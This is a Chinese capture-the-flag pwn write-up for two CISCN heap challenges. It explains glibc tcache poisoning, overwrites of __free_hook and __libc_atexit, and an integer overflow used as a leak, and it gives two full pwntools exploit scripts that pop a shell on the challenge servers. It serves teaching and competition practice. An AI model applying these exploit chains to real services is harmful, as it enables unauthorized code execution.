## [[CISCN 2021 初赛]lonelywolf](https://www.nssctf.cn/problem/856)

> Pwn · 堆 · glibc 2.27 · tcache poisoning / `__free_hook`

---

### 基本信息

#### 保护

```c
Arch:     amd64-64-little  
RELRO:    Full RELRO  
Stack:    Canary found  
NX:       NX enabled  
PIE:      PIE enabled  
FORTIFY:  Enabled
```

Full RELRO 让 GOT 只读，但 glibc 2.27 的 `__free_hook` 可写，所以走 hook 即可；PIE 的基址不影响 `__free_hook` 计算（libc 基址由泄露得到）

#### 菜单与函数

```c
unsigned __int64 allocate()
{
  size_t size_1; // rbx
  void *buf; // rax
  size_t size; // [rsp+0h] [rbp-18h] BYREF
  unsigned __int64 v4; // [rsp+8h] [rbp-10h]

  v4 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf(&unk_F44, &size);
  if ( !size )
  {
    __printf_chk(1LL, "Size: ");
    __isoc99_scanf(&unk_F44, &size);
    size_1 = size;
    if ( size > 0x78 )
    {
      __printf_chk(1LL, "Too large");
    }
    else
    {
      buf = malloc(size);
      if ( buf )
      {
        ::size = size_1;
        buf = buf;
        puts("Done!");
      }
      else
      {
        puts("allocate failed");
      }
    }
  }
  return __readfsqword(0x28u) ^ v4;
}
```

```c
unsigned __int64 edit()
{
  _BYTE *buf; // rbx
  char *v1; // rbp
  __int64 v3; // [rsp+0h] [rbp-28h] BYREF
  unsigned __int64 v4; // [rsp+8h] [rbp-20h]

  v4 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf(&unk_F44, &v3);
  if ( !v3 )
  {
    if ( buf )
    {
      __printf_chk(1LL, "Content: ");
      buf = buf;
      if ( size )
      {
        v1 = (char *)buf + size;
        while ( 1 )
        {
          read(0, buf, 1uLL);
          if ( *buf == 10 )
            break;
          if ( ++buf == v1 )
            return __readfsqword(0x28u) ^ v4;
        }
        *buf = 0;
      }
    }
  }
  return __readfsqword(0x28u) ^ v4;
}
```

```c
unsigned __int64 show()
{
  __int64 v1; // [rsp+0h] [rbp-18h] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-10h]

  v2 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf(&unk_F44, &v1);
  if ( !v1 && buf )
    __printf_chk(1LL, "Content: %s\n", (const char *)buf);
  return __readfsqword(0x28u) ^ v2;
}
```

```c
unsigned __int64 delete()
{
  __int64 v1; // [rsp+0h] [rbp-18h] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-10h]

  v2 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf(&unk_F44, &v1);
  if ( !v1 && buf )
    free(buf);
  return __readfsqword(0x28u) ^ v2;
}
```

|函数（地址）|行为|
|---|---|
|`init()` `0xac0`|`setvbuf(stdin/stdout/stderr, NULL, 2, 0)`；**没有** seccomp 设置|
|`allocate()` `0xb60`|读 Index，只接受 0；读 Size，`size > 0x78` 时打印 “Too large”；`malloc(size)` 后把 size / ptr 存进 PIE+0x202050 / +0x202058|
|`delete()` `0xc60`|Index==0 且 ptr 非空 → `free(ptr)`；**ptr 不清零**|
|`show()` `0xcd0`|`__printf_chk(1, "Content: %s\n", ptr)`|
|`edit()` `0xda0`|打印 `"Content: "`，逐字节 `read(0, ptr+i, 1)`，遇 `0x0a` 就把该字节改成 `\0` 并停，最多写 size 字节|

### glibc 2.27 tcache 背景

#### 两个注意点

1. **malloc 命中 tcache 的判定在 2.27 看 `entries[idx] != NULL`，不看 counts**： `__libc_malloc` 里是 `tcache->entries[tc_idx] != NULL` → `tcache_get()`；`counts[tc_idx]--` 是在命中之后才做。counts 只在 `free` 的容量判断（`counts[idx] < 7`）里用。更新版本（2.31 左右起）才改成看 `counts[tc_idx] > 0`
    
2. **tcache 管理块是一块普通 chunk 的 user data**。它在 unsorted bin 中时，`fd/bk` 就写在 user data 开头 16 字节；这 16 字节同时就是 `counts[0..15]`。所以 `counts` 与 unsorted `fd/bk` 是**同一片内存的两种身份**，不是两个区域


| 地址        | 当 tcache 结构体用时 | 当它在 unsorted bin 里时（被 free）|
| --------- | -------------- | ------------------------------------ |
| heap+0x10 | counts[0..7]   | fd = main_arena+0x60 = libc+0x3ebca0 |
| heap+0x18 | counts[8..15]  | bk = main_arena+0x60                 |
| heap+0x20 | counts[16..23] | （未用，保持原值）                   |
| ...       | ...            | ...                                  |
| heap+0x50 | entries[0]     | entries[0]                           |
| heap+0x80 | entries[6]     | entries[6]                           |

---

### 利用思路

#### 总览

|#|目标|关键操作|结果|
|---|---|---|---|
|1|泄 heap|`add(0x78)` → free → 改 key → 再 free 自环 → show|`heap_base = leak - 0x260`|
|2|拿 tcache 管理块|`edit(p64(heap+0x10))` → `add(0x78)` ×2|第二次 `add` 返回 `heap+0x10`，ptr 指向 tcache struct；同时 `entries[6]` 留下脏值 `0x1000000000000`|
|3|伪造 0x250 桶满 → 泄 libc|`edit(counts[7]=1, counts[35]=7)` → delete → show|0x250 块进 unsorted；`show` 读出 `fd` → `libc_base = leak - (__malloc_hook+0x70)`|
|4|重建 tcache、打 `__free_hook`|`edit(p64(unsorted_head)*2 + b'\0'*0x60 + p64(__free_hook))` → `add(0x78)` → `edit(p64(system))`|tcache_get(6) 返回 `__free_hook`，写入 `system`|
|5|触发|`add(0x10)`（ptr 回到 `heap+0x10`）→ `edit(b'/bin/sh\0')` → `delete()`|`__free_hook(ptr)` = `system("/bin/sh")`|

#### 第 1 步：heap 泄露

```python
add(0x78)            # A 在 heap+0x260  
delete()             # free(A)：A->next=NULL, A->key=tcache, entries[6]=A, counts[6]=1  
edit(b'A'*0x10)      # 覆盖 A 的 next/key，key 不再是 tcache，绕过 double-free 检测  
delete()             # free(A) 再次入 tcache：A->next = A → 自环；counts[6]=2  
show()               # printf("%s", A) 打印 A->next（A 自己的地址，6 字节）  
heap_base = u64(io.recvn(6)+b'\0\0') - 0x260
```

- `show` 用 `%s`，遇 NUL 停；堆地址 48 位、高 2 字节为 0，所以读 6 字节补 0 即可。
    
- 第一次 free 后 `key` 写的是 tcache 指针；`edit` 写 16 个 `A` 把它改掉，二次 free 时 `e->key == tcache` 的检查就不成立。
    
- 第二次 free 把 `A->next` 设为原链表头（就是 A 自己）→ 单元素自环；`show` 读出的就是 `A` 的地址。
    

#### 第 2 步：把 `tcache_perthread_struct` 当 chunk 拿回来

```python
tcache_struct_addr = heap_base + 0x10  
edit(p64(tcache_struct_addr))   # A->next = tcache struct  
add(0x78)                       # 返回 A；entries[6] = tcache_struct  
add(0x78)                       # 返回 tcache_struct (heap+0x10)；同时产生脏 entries[6]
```

第二次 `add(0x78)` 走 `tcache_get(6)`：`e = tcache_struct`（即 `heap+0x10`），执行

```c
tcache->entries[6] = e->next;   // e->next 读的是结构体开头 8 字节 counts[0..7] = 1<<48  
--tcache->counts[6];            // 1 → 0  
e->key = NULL;                  // 即 heap+0x18 清零
```

此时 `entries[6] = 0x0000010000000000 = 0x1000000000000`，`counts` 全 0。**这是原 a.py 崩的根因**

```c
# 原脚本 line 41：只写 40 字节 counts[0..39]，碰不到偏移 0x70 的 entries[6]  
edit(p64(0x0100000000000000) + b'\x00'*0x18 + p64(0x0000000007000000))  
#   counts[7]=1, counts[35]=7, 其余 0（新行符把 counts[40] 置 0）
```

#### 第 3 步：free 进 unsorted bin 泄 libc

```python
delete()   # free(ptr = heap+0x10)，size=0x250 → tc_idx=35；counts[35]=7 → 不进 tcache  
           # 走 _int_free → 放进 unsorted bin：fd/bk = main_arena+0x60 写到 heap+0x10/+0x18  
show()     # 从 heap+0x10 读 fd  
libc_base = u64(io.recvn(6)+b'\0\0') - (libc.sym.__malloc_hook + 0x70)
```

- `unsorted_chunks(av)` 的地址是 `main_arena+0x60 = __malloc_hook+0x10+0x60 = __malloc_hook+0x70`；单块时 `fd=bk=该地址`。
    
- 因此 `leak - 0x3ebca0`（`libc.sym.__malloc_hook+0x70`）= `libc_base`。
    
- 这次 free 同时把 `counts[0..15]` 覆盖成了 `fd/bk`（就是为什么随后 show 能泄 libc）。
    

#### 第 4 步：重设 `entries[6]`，同时保留 unsorted `fd/bk`

泄露后 `ptr` 仍指向 `heap_base+0x10`、程序记录的 size=0x78，所以可以再写 0x78 字节：
```python
unsorted_head = libc_base + libc.sym.__malloc_hook + 0x70   # = main_arena+0x60 = 泄露值  
payload = p64(unsorted_head) * 2 + b'\x00' * 0x60 + p64(__free_hook)  
#          └─ 前 16 字节：写回 U->fd/U->bk（别破坏 unsorted 链）  
#            └─ 0x60 字节：counts[16..63] + entries[0..5] 清零  
#                              最后 8 字节在结构体偏移 0x70 → entries[6] = __free_hook  
assert len(payload) == 0x78  
edit(payload)
```

之后：

```python
add(0x78)       # __libc_malloc 看 entries[6]=__free_hook → tcache_get(6) 返回 __free_hook  
                # （entries[6]=*(__free_hook)=0；counts[6]--；e->key=NULL 写 __free_hook+8）  
edit(p64(system))   # __free_hook = system  
add(0x10)       # tcache[0x20] 空 → _int_malloc(0x20)：把 unsorted 的 U(0x250) 摘链、  
                # 归 smallbin、由 binmap 选中并切分 → 返回 U 的前 0x20，即 heap+0x10  
edit(b'/bin/sh\x00')  
delete()        # free(ptr) → __free_hook(ptr) = system("/bin/sh") → 弹 shell
```

> 为什么 `add(0x10)` 不崩：`unsorted_head` 被写回前 16 字节，`_int_malloc` 摘链时 `bck = victim->bk = unsorted_head` 合法；0x250 块被切成 0x20 返回 `heap+0x10`。

---



### EXP

```python
from pwn import *
#io = process('./lonelywolf.lonelywolf_patched')
io = remote('node4.anna.nssnode.cn',23395)
elf = ELF('./lonelywolf.lonelywolf_patched')
libc = ELF('./libc.so.6')

def add(size):
    io.sendlineafter(b'Your choice: ', b'1')
    io.sendlineafter(b'Index: ', b'0')
    io.sendlineafter(b'Size: ', str(size).encode())


def edit(content):
    io.sendlineafter(b'Your choice: ', b'2')
    io.sendlineafter(b'Index: ', b'0')
    io.sendlineafter(b'Content: ', content)


def show():
    io.sendlineafter(b'Your choice: ', b'3')
    io.sendlineafter(b'Index: ', b'0')


def delete():
    io.sendlineafter(b'Your choice: ', b'4')
    io.sendlineafter(b'Index: ', b'0')
add(0x78)
delete()
edit(b'A'*0x10)
#attach(io)
#pause()
delete()
show()
io.recvuntil(b'Content: ')
heap_base = u64(io.recvn(6)+b'\x00\x00') - 0x260
success(f'heap_base = {hex(heap_base)}')

tcache_struct_addr = heap_base + 0x10
edit(p64(tcache_struct_addr))
add(0x78)
add(0x78)
edit(p64(0x0100000000000000) + b'\x00'*0x18 + p64(0x0000000007000000))
delete()
show()

io.recvuntil(b'Content: ')
libc_base = u64(io.recvn(6)+b'\x00\x00') - (libc.sym.__malloc_hook + 0x70)
success(f'libc_base = {hex(libc_base)}')

__free_hook = libc_base + libc.sym["__free_hook"]
system = libc_base + libc.sym.system
success(f'__free_hook = {hex(__free_hook)}')
success(f'system = {hex(system)}')

unsorted_head = libc_base + libc.sym.__malloc_hook + 0x70
payload =p64(unsorted_head)*2 + b'\x00' * 0x60 + p64(__free_hook)
edit(payload)
add(0x78)
edit(p64(system))
add(0x10)
edit(b'/bin/sh\x00')
delete()

io.interactive()
```

---

### 四个踩坑点（人机问答）

####  “把 `counts[6]` 清 0，malloc 就不从 tcache 取脏指针了吧？”——在 2.27 不成立

`edit(b'\0'*0x40)` 是把 64 个 counts 全清 0，包括 `counts[6]`）

`__libc_malloc` 的 tcache 分支反汇编（libc 2.27）：

```c
972c0: lea    (%rcx,%rax,8),%rsi      ; rcx=tcache, rax=tc_idx  
972c4: mov    0x40(%rsi),%rdx         ; rdx = tcache->entries[tc_idx]  
972c8: test   %rdx,%rdx  
972cb: je     971ac                   ; entries 为 NULL 才去 _int_malloc  
972d7: mov    (%rdx),%rdi             ; e->next：解引用脏指针 → SIGSEGV  
972de: subb   $0x1,(%rcx,%rax,1)      ; counts[tc_idx]-- 是命中之后才做
```

2.27 看的是 `entries[tc_idx] != NULL`，counts 根本不参与“是否命中”的判定；更新版本（2.31 左右起）才改成看 `counts[tc_idx] > 0`

#### “那把 `entries[6]` 也清 0 总行了吧？”——脏指针没了，但 unsorted 链断了

把 line 57 改成 `edit(b'\x00'*0x40 + p64(0)*7)`（0x78 字节）后，dump：

```c
[AFTER edit(b"\0"*0x40 + p64(0)*7)]  
  tcache entries nonzero = {}                         ← entries[6] 真没了  
  freed U chunk @heap: fd(U->fd)=0x0 bk(U->bk)=0x0    ← 但 U 的 fd/bk 也被写 0  
  unsorted head (main_arena+0x60): fd=U bk=U         ← libc 的链头还指着 U  
add(0x78) -> EOF (SIGSEGV)
```

`entries[6]=0` 让 malloc 转走 `_int_malloc`；`_int_malloc` 从 unsorted bin 取 U，`bck = victim->bk = 0`，摘链 `bck->fd = ...` 写地址 0x10 → SIGSEGV。gdb 回放 core：

```c
#0  _int_malloc (av=main_arena, bytes=120) at malloc.c:3789  
#1  __GI___libc_malloc (bytes=120) at malloc.c:3067  
rip = _int_malloc+765 ; rdi = 0x0 ; rax = U ; rdx = 0x250  
=> _int_malloc+765: mov %r13,0x10(%rdi)     ; bck->fd，bck=NULL
```

**正确写法**：要清 `entries[6]` 也可以，但前 16 字节必须写回 `unsorted_head` 两遍：

```python
payload = p64(unsorted_head)*2 + b'\x00'*0x60 + p64(0)   # entries[6]=0  
edit(payload)  
add(0x78)   # 不崩，_int_malloc 返回 heap+0x10（只是回到原 tcache 结构体，没有任意写）
```

所以这条路只能“绕开”，想 getshell 仍应设成 `__free_hook`

#### “`heap_base+0x10` 不是 counts 吗，怎么又是 fd/bk？”

是同一片内存。**tcache_perthread_struct 就是 `heap_base` 处那个 0x250 chunk 的 user data**。`free(ptr)` 后它进了 unsorted bin，glibc 把 bin 的 `fd/bk` 写进 user data 开头：`fd` 在 `heap+0x10`、`bk` 在 `heap+0x18`，**覆盖 `counts[0..15]`**。在 free 之前（line 41 的 edit）那里是 counts；free 之后（line 42 delete 到 line 57 edit 之前）那里就是 fd/bk

```c
heap+0x00   prev_size  
heap+0x08   size = 0x251  
heap+0x10   free 前 counts[0..7]   |  free 后 fd = main_arena+0x60  
heap+0x18   free 前 counts[8..15]  |  free 后 bk = main_arena+0x60  
heap+0x20   counts[16..23]（unsorted 用不到 fd_nextsize，保留原值）  
...  
heap+0x50   entries[0]  
heap+0x80   entries[6]   （结构体偏移 0x70）
```

`show()` 为什么能泄 libc？因为它正从 `heap+0x10` 读 `fd` 的字节。dump 到的 `counts[0..15]` 形如 `[160,60,223,152,61,125,0,0, 160,60,223,152,61,125,0,0]`，就是同一个 6 字节指针写了两遍

#### “ `malloc(0x78)` 找的是 0x80 的块，为什么要管 0x250 的 unsorted 块？”

**因为 unsorted bin 不按大小分桶**，里面是一条混着所有大小的双向链表（fastbin/tcache 装不下的都先挂这里）。tcache 未命中后 `_int_malloc` 必须在找精确 bin/top **之前**把整条 unsorted 链扫一遍：

```c
while ((victim = unsorted_chunks(av)->bk) != unsorted_chunks(av)) {  
    bck = victim->bk;                 /* ① 先读 bk */  
    if (size 不合法) malloc_printerr(...);  
    size = chunksize(victim);  
    ...  
    unsorted_chunks(av)->bk = bck;    /* ② 摘链，在 size==nb 判断之前 */  
    bck->fd = unsorted_chunks(av);    /*    崩在这里 */  
    ...  
    if (size == nb) return victim;    /* ③ 恰好 0x80 才直接返回 */  
    /* 不是 0x80 → 按自身 size 放进 smallbin/largebin，继续 */  
}  
/* ④ unsorted 空了以后 binmap 找最小够用块：0x250 ≥ 0x80 → 切 0x80 返回，余 0x1d0 */
```

所以 0x250 的 U 不但会被“扫到”，还会在归桶后被 binmap 选中、切成 0x80 用来满足这次 `malloc(0x78)`（“绕开”实验里 `add(0x78)` 返回 `heap+0x10`，chunk 头 size 变成 0x81 就是证据）。请求大小不等于 0x250，不能让它跳过。

---

### 总结与知识点

1. **glibc 2.27 的 tcache 命中判定是 `entries[tc_idx] != NULL`**，counts 只管 free 容量；不要按新版 glibc 的“counts>0”去推
    
2. **把 `tcache_perthread_struct` 当 chunk 返回会有自指副作用**：`tcache_get` 把结构体开头 `counts[0..7]` 读成 `e->next` 写进 `entries[idx]`。拿到 tcache 结构体后要主动清理/利用 `entries[idx]`，否则下一次同大小 malloc 就会踩雷。
    
3. **tcache 结构体与 unsorted bin 共用一块内存**：free 后 `counts[0..15]` 被 `fd/bk` 覆盖；任何 0x78 字节的重写都要把 `fd/bk` 写回 `main_arena+0x60`
    
4. **unsorted bin 不分桶**：请求 0x80 也要先遍历并摘链 0x250 的块；摘链读 `victim->bk`，在 `size == nb` 判断之前，破坏了必崩
    


## [[CISCN 2022 初赛]newest_note](https://www.nssctf.cn/problem/2351)

很有意思的题目，迄今为止最喜欢的题目

对题目信息就不多介绍了，将来根据 EXP 应该也能回忆起来吧 ~~（但愿如此）~~

### EXP

```python
from pwn import *
context(arch = 'amd64',os = 'linux')
#io = process('./newest_note_patched')
io = remote('node4.anna.nssnode.cn',22702)
elf = ELF('./newest_note_patched')
libc = ELF('libc.so.6')

def debug():
        attach(io)
        pause()
def pages():
        io.sendlineafter(b':',b'536891392')  # 0x20005000
def add(index,content):
        io.sendlineafter(b':',b'1')
        io.sendlineafter(b'Index:',str(index).encode())
        io.sendafter(b'Content:',content)
def show(index):
        io.sendlineafter(b':',b'3')
        io.sendlineafter(b'Index:',str(index).encode())
def free(index):
        io.sendlineafter(b':',b'2')
        io.sendlineafter(b'Index:',str(index).encode())
# =========================
pages()
'''
arr_start = mmap + 0x10
libc_base = mmap + 0x2c000 = arr_start + 0x2bff0
main_arena = libc_base + 0x218c60 = arr_start + 0x244c50
top = main_arena + 0x60   = arr_start + 0x244cb0 = arr_start + 0x48996*8 = arr_start + 297366*8
bins0 = main_arena + 0x70 = arr_start + 0x244cc0 = arr_start + 0x48998*8 = arr_start + 297368*8
bins2 = main_arena + 0x80 = arr_start + 0x244cd0 = arr_start + 0x4899a*8 = arr_start + 297370*8
'''

show(297368)
io.recvuntil(b'Content: ')
heap_base = u64(io.recvn(6)+b'\x00\x00') - 0x290
success(hex(heap_base))
show(297370)
io.recvuntil(b'Content: ')
libc_base = u64(io.recvn(6)+b'\x00\x00') - (libc.sym.main_arena + 0x60)
success(hex(libc_base))
# =========================
for i in range(10):
        add(i, b"A"*0x30)
for i in range(7):
        free(i)
free(7)
free(8)
free(7)
for i in range(7):
        add(i, b"A"*0x30)

one_gadget_list = [0xeeccf,0xeecd2,0xeedb8,0x11143a]
one_gadget = libc_base + one_gadget_list[2]
target     = libc_base + 0x21a6c0
add(7, p64(target ^ (heap_base >> 12)))
add(0, b"B")
add(1, b"B")
add(2, p64(0) + p64(one_gadget))
#debug()
io.sendlineafter(b':', b'4')

io.interactive()
```

### 解读

分两步走：先泄露 heap_base 和 libc_base，然后覆写 exit_hook，准确来说应该是 `__libc_atexit`

#### 泄露 heap_base 和 libc_base

程序开始时让我们输入页数，后来我们 add/show/delete 堆块时会由此限制

```c
pages_num = get_index();
arr = (char **)malloc(8 * pages_num);   // 长度按 32 位截断
// 后续索引检查用的却是完整的 pages
```

但这里存在整数溢出
这是一个 32 位算术截断：分配长度被截成低 32 位，校验的计数却没有，从而，show 时下标就几乎没有了限制

```c
int show()
{
  int index; // [rsp+Ch] [rbp-4h]

  printf("Index: ");
  index = get_index();
  if ( index < 0 || index >= pages_num )
    return puts("Invalid index.");
  printf("Content: ");
  return puts(arr[index]);
}
```

把它利用起来，就引出了本文的第一个主题：**brk heap 与 mmap chunk 是两种不同的分配世界**

glibc 的默认 mmap 阈值是：

```c
128 KiB = 0x20000 = 131072 字节
```

对于大请求，`malloc` 不再向 brk 顶部要内存，而是直接 `mmap` 一块匿名内存，返回一个独立的“mmap chunk”。

取：

```c
pages = 0x20005000
```

32 位左移的结果：

```c
pages << 3 = 0x100028000
低 32 位     = 0x28000
```

`0x28000` 大于 `0x20000`，于是这次数组分配会走 mmap；但全局的 `pages` 仍然是 `0x20005000` 这么大的数，后面的索引边界检查几乎不起作用。

所以此时程序里同时存在两种内存：

```c
arr（指针数组，0x28000 字节） → mmap，独立匿名映射，通常紧贴 libc 下方
10 个 0x30 的小 note          → brk heap，交给 tcache / fastbin 管理
```

**这就是理解整题最关键的分界**

```c
pwndbg> vmmap
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
             Start                End Perm     Size  Offset File (set vmmap-prefer-relpaths on)
    0x621698fb8000     0x621698fb9000 r--p     1000       0 newest_note_patched
    0x621698fb9000     0x621698fba000 r-xp     1000    1000 newest_note_patched
    0x621698fba000     0x621698fbb000 r--p     1000    2000 newest_note_patched
    0x621698fbb000     0x621698fbc000 r--p     1000    2000 newest_note_patched
    0x621698fbc000     0x621698fc0000 rw-p     4000    3000 newest_note_patched
    0x6216c2e7a000     0x6216c2e9b000 rw-p    21000       0 [heap]
    0x758f4ebca000     0x758f4ebf6000 rw-p    2c000       0 [anon_758f4ebca]
    0x758f4ebf6000     0x758f4ec22000 r--p    2c000       0 libc.so.6
    0x758f4ec22000     0x758f4edb6000 r-xp   194000   2c000 libc.so.6
    0x758f4edb6000     0x758f4ee0a000 r--p    54000  1c0000 libc.so.6
    0x758f4ee0a000     0x758f4ee0b000 ---p     1000  214000 libc.so.6
    0x758f4ee0b000     0x758f4ee0e000 r--p     3000  214000 libc.so.6
    0x758f4ee0e000     0x758f4ee11000 rw-p     3000  217000 libc.so.6
    0x758f4ee11000     0x758f4ee20000 rw-p     f000       0 [anon_758f4ee11]
    0x758f4ee20000     0x758f4ee24000 r--p     4000       0 [vvar]
    0x758f4ee24000     0x758f4ee26000 r--p     2000       0 [vvar_vclock]
    0x758f4ee26000     0x758f4ee28000 r-xp     2000       0 [vdso]
    0x758f4ee28000     0x758f4ee29000 r--p     1000       0 ld-linux-x86-64.so.2
    0x758f4ee29000     0x758f4ee51000 r-xp    28000    1000 ld-linux-x86-64.so.2
    0x758f4ee51000     0x758f4ee5b000 r--p     a000   29000 ld-linux-x86-64.so.2
    0x758f4ee5b000     0x758f4ee5d000 r--p     2000   32000 ld-linux-x86-64.so.2
    0x758f4ee5d000     0x758f4ee5f000 rw-p     2000   34000 ld-linux-x86-64.so.2
    0x7ffdfbaf2000     0x7ffdfbb13000 rw-p    21000       0 [stack]
```

从 0x758f4ebca000 到 0x758f4ebf6000 就是mmap分配的区域，夹在 heap 与 libc 之间

泄露的过程则需要对 main_arena 的布局需要更深的理解
数据的计算在 EXP 里面也有所体现，就不说了,还是挺详细的，拖下来看得更清楚

```python
'''
arr_start = mmap + 0x10
libc_base = mmap + 0x2c000 = arr_start + 0x2bff0
main_arena = libc_base + 0x218c60 = arr_start + 0x244c50
top = main_arena + 0x60   = arr_start + 0x244cb0 = arr_start + 0x48996*8 = arr_start + 297366*8
bins0 = main_arena + 0x70 = arr_start + 0x244cc0 = arr_start + 0x48998*8 = arr_start + 297368*8
bins2 = main_arena + 0x80 = arr_start + 0x244cd0 = arr_start + 0x4899a*8 = arr_start + 297370*8
'''
```


#### exit_hook

拿到 libc 和 heap 之后，剩下的问题就是“往哪写”。栈 ROP 是一个办法，但这里更有意思的是走 `exit`

##### 先看正常退出的调用链

`main` 里选 4，打印 `Goodbye!`，然后 `return 0`。看起来到此结束，但对 glibc 来说还没结束：

```c
main return 0
→ __libc_start_call_main 调用 exit(0)
→ exit 调用 __run_exit_handlers(status, &__exit_funcs, true, true)
→ 遍历注册的退出函数（__exit_funcs 链表）
→ 最后 RUN_HOOK(__libc_atexit, ())
→ 遍历 __libc_atexit 里的函数指针并调用
```

`__run_exit_handlers` 里对应的关键机器码非常直白：

```c
libc+0x4957c: lea rbx, [rip+...]    # rbx = __start___libc_atexit = libc+0x21a6c8
libc+0x49583: lea r12, [rip+...]    # r12 = __stop___libc_atexit  = libc+0x21a6d0
...
libc+0x49590: call qword ptr [rbx]  # 调用表里的函数指针
libc+0x49592: add rbx, 8
libc+0x49596: cmp rbx, r12
libc+0x49599: jb  0x49590
```

**最终调用 hook 的指令就是 `libc+0x49590` 的 `call qword ptr [rbx]`**

##### `__libc_atexit` 是一张什么表

在附件 libc 里可以直接查：

```bash
readelf -SW artifacts/libc.so.6 | grep -E 'libc_atexit|libc_IO_vtables|\.bss'
```

```c
[33] __libc_IO_vtables  0x219960   size 0xd68
[34] __libc_atexit      0x21a6c8   size 0x8
[35] .bss               0x21a6e0
```

它只有一个 qword 大小。再看符号和初始内容：

```bash
readelf -sW artifacts/libc.so.6 | grep -E \
  '__start___libc_atexit|__stop___libc_atexit|_IO_cleanup|__run_exit_handlers'

readelf -x __libc_atexit artifacts/libc.so.6
```

```c
__start___libc_atexit = 0x21a6c8
__stop___libc_atexit  = 0x21a6d0
_IO_cleanup           = 0x92af0

__libc_atexit 节内容：f0 2a 09 00 00 00 00 00  → 0x92af0
```

所以：

```c
*(uint64_t *)(libc_base + 0x21a6c8) = libc_base + 0x92af0 = _IO_cleanup
```

这是一张只有一个元素的函数指针表，初始存放 `_IO_cleanup`。程序正常退出时，`RUN_HOOK` 会把它叫出来

##### 为什么选它，而不是 `__exit_funcs` / `__free_hook`

- `__exit_funcs` 里注册的 `ef_cxa` 等函数指针通常经过指针保护（`PTR_MANGLE`，`ror/rol` 加 `fs:0x30` 中的 guard），不知道 guard 时直接写裸地址会被解密成垃圾。
- glibc 2.34 的 `__free_hook` / `__malloc_hook` 虽然可能还有符号，但已经不在正常分配路径里被调用了。=
- `__libc_atexit` 这里的调用是：

```c
call qword ptr [rbx]
```

**没有指针加密，没有参数要求，直接跳。** 这对我们太友好了。

另外，一些文章所说的 `exit_hook` 其实是 ld 里的 `_rtld_global._dl_rtld_lock_recursive` 之辈，那需要另算 ld 基址和偏移。`exit_hook` 本身不是导出符号，真正要看的是“哪个退出路径调用了哪张函数指针表”。本题用的是 `__libc_atexit`

##### 为什么写入地址是 `libc+0x21a6c0`，而不是槽本身 `0x21a6c8`

这是整条链里最容易“会抄但不懂”的地方

我们通过 tcache poisoning 得到的是一次“让 `malloc(0x30)` 返回指定地址”的能力。但 tcache 有对齐要求：

```
malloc 返回的用户指针必须 16 字节对齐
```

而真正的函数指针槽：

```c
libc + 0x21a6c8   % 16 == 8    ← 不对齐
```

所以需要把目标往前退 8 字节：

```c
libc + 0x21a6c0   % 16 == 0    ← 对齐
```

布局是：

```c
libc+0x21a6c0 : [ 8 字节填充 ] ← malloc 返回的起点
libc+0x21a6c8 : [ _IO_cleanup 指针 ] ← 实际的 __libc_atexit 槽
libc+0x21a6d0 : [ __stop___libc_atexit ]
libc+0x21a6e0 : [ .bss 开始 ]
```

于是发送 16 字节：

```python
p64(0) + p64(libc_base + one_gadget)
```

实际效果：

```c
libc+0x21a6c0: 0
libc+0x21a6c8: one_gadget   ← 槽被改掉
```

`0x21a6c8` 才是 hook 槽；`0x21a6c0` 只是对齐后的写入起点。第一个 qword 的 0 是为了“走到槽”，不是为了触发。

这两个地址还可以在代码里自动算，不必背：

```python
slot = libc_base + libc.sym["__start___libc_atexit"]   # libc+0x21a6c8
target = slot - 8                                      # libc+0x21a6c0
```

**注意只发 16 字节，不要补满 0x30。** 程序是 `read(0, ptr, 0x30)`，短读合法；如果按普通 note 补 48 字节，就会写到 `0x21a6e0` 之后的 `.bss`，可能破坏退出状态。原脚本里的 `add` 要使用 `sendafter`，不能 `sendlineafter` 多带一个换行。
